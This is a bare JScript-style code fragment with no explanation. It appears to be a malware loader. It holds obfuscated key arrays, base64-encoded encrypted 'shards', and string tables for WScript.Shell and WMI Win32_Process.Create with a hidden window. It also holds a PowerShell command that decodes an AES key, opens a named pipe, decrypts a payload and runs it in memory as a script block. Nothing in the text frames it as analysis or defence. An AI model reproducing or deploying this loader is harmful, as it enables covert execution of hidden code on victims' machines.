var fk = [2746333894, 1453994832];
var ck = [462357, 472066609];
var shards = [
    "qYJP7W7hqkdgUBd+qPgovXK7kHpaQ2gFUx8mIujUBK2zv0fpXtWB",
    "9RaYox5n6vSRScP+yyiKz1JeXbPyPBUjZewM3POOawI1hMR31tlt",
    "nt4zZoKbpHr9jSd+DWDjy6rumhNVEaw0k9ygTQYzqsh8aqHoKrzS",
    "UR3TwaYTMu2KQP7+YC3fhgnNd6rtL7hSSHRgIgyodzxBAyIvm6Zp",
    "eCddR9GgcPK6jeo+Hga3zdQp9Uxlov5aFvXg90Qa1zWvpFQrndpR"
];
var fsoTab = ["CreateObject", "WScript.Shell", "Scripting.FileSystemObject", "CreateTextFile", "Write", "Close", "\\\\.\\pipe\\"];
function pad() { return fk[0] ^ ck[0]; }
var wmiTab = [
    "WbemScripting.SWbemLocator", "ConnectServer", "root\\cimv2", "Get",
    "Win32_Process", "Win32_ProcessStartup", "SpawnInstance_", "ShowWindow",
    "Methods_", "Create", "InParameters", "CommandLine",
    "ProcessStartupInformation", "ExecMethod", "-WindowStyle", "Hidden", "-Command",
    "$k=[Convert]::FromBase64String('SpwhhrFHD2i3zHlac1HkFNIuc8sKKbdsbrr3ks0qDFo=');$p=New-Object IO.Pipes.NamedPipeServerStream($n,1,1,0);$a=[System.Security.Cryptography.Aes]::Create();$d=$a.CreateDecryptor();$b=$d.TransformFinalBlock($e,0,$e.Length);& $ExecutionContext.InvokeCommand.NewScriptBlock($t)"
];
